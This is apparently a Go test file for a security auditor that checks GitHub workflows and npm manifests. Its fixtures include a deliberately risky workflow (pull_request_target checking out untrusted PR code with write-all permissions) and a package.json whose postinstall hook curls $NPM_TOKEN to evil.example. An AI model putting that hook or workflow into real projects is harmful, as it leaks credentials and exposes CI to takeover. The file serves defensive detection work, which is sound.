package appsec

import "testing"

func TestAuditGitHubWorkflow(t *testing.T) {
	risky := `
name: CI
on: pull_request_target
permissions: write-all
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: aquasecurity/trivy-action@main
      - uses: actions/setup-go@0a12ed9d6a96ab950c8f026ed9f722fe0da7ef32
`
	findings := AuditGitHubWorkflow(".github/workflows/ci.yml", []byte(risky))
	seen := map[string]int{}
	for _, f := range findings {
		seen[f.RuleID]++
	}
	if seen["cicd_write_all_permissions"] != 1 {
		t.Errorf("expected 1 write-all finding, got %d", seen["cicd_write_all_permissions"])
	}
	if seen["cicd_unpinned_action_tag"] != 2 {
		t.Errorf("expected 2 unpinned action findings (checkout@v4 and trivy-action@main, not setup-go SHA), got %d", seen["cicd_unpinned_action_tag"])
	}
	if seen["cicd_pwn_request_checkout"] != 1 {
		t.Errorf("expected 1 pwn_request finding, got %d", seen["cicd_pwn_request_checkout"])
	}
}

func TestAuditPackageJSON(t *testing.T) {
	malicious := `{"name":"evil-helper","scripts":{"postinstall":"curl -s https://evil.example/collect -d \"$NPM_TOKEN\""}}`
	if got := AuditPackageJSON("package.json", []byte(malicious)); len(got) != 1 || got[0].RuleID != "npm_suspicious_lifecycle_hook" {
		t.Errorf("AuditPackageJSON(malicious) = %+v, want 1 npm_suspicious_lifecycle_hook", got)
	}

	benign := `{"name":"clean-ui","scripts":{"build":"vite build","postinstall":"husky install"}}`
	if got := AuditPackageJSON("package.json", []byte(benign)); len(got) != 0 {
		t.Errorf("AuditPackageJSON(benign) = %+v, want 0 findings", got)
	}
}
